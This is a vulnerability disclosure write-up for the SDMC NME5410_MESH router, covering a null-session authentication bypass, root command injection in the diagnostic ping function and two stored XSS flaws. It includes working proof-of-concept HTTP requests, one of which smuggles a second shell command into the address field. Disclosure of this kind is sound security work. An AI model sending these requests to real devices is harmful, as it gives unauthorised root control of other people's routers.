# Summary
On August 13, I reported a few vulnerabilities in SDMC NME5410_MESH (S09.44.03.029) to CERT Polska. The issues included an authentication bypass where the device accepts a null ubus session, allowing unauthenticated users to access the web panel and API. There was also a Command Injection in the diagnostic tool that allows running commands as root and two stored XSS.

## 1. Authentication Bypass via Null Ubus Session (CVE-2026-141248)

The web panel communicates with the router using JSON-RPC over `ubus`. Normally, you have to log in first to get a valid session id. 
The problem is if you just pass a null session id (`00000000000000000000000000000000`), the router accepts it and treats you like a logged-in admin 

```
POST /ubus/session.lockTimeGet HTTP/1.1
Host: 192.168.1.1
Content-Type: application/json

{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "call",
  "params": [
    "00000000000000000000000000000000",
    "xlink.system",
    "deviceInfoGet",
    {}
  ]
}
```

## 2. Command Injection in Diagnostic Tool (CVE-2026-141250)

`xlink.diagnostics.pingSet` passes the `address` value to the shell without proper sanitization, which leads to Command Injection as root. It's important to use `$IFS` instead of spaces. It works for IPv4 and domain inputs.

```
POST /ubus/xlink.diagnostics.pingSet HTTP/1.1
Host: 192.168.1.1
Content-Type: application/json

{
  "jsonrpc": "2.0",
  "id": 1827,
  "method": "call",
  "params": [
    "00000000000000000000000000000000",
    "xlink.diagnostics",
    "pingSet",
    {
      "data": {
        "address": "1.1.1.1;sleep$IFS5"
      }
    }
  ]
}
```

## 3. Stored XSS (CVE-2026-141249 and CVE-2026-141251)

Parental Control `description` and MAC Address Control `deviceName` are saved and displayed in the web panel without escaping which leads to Stored XSS.
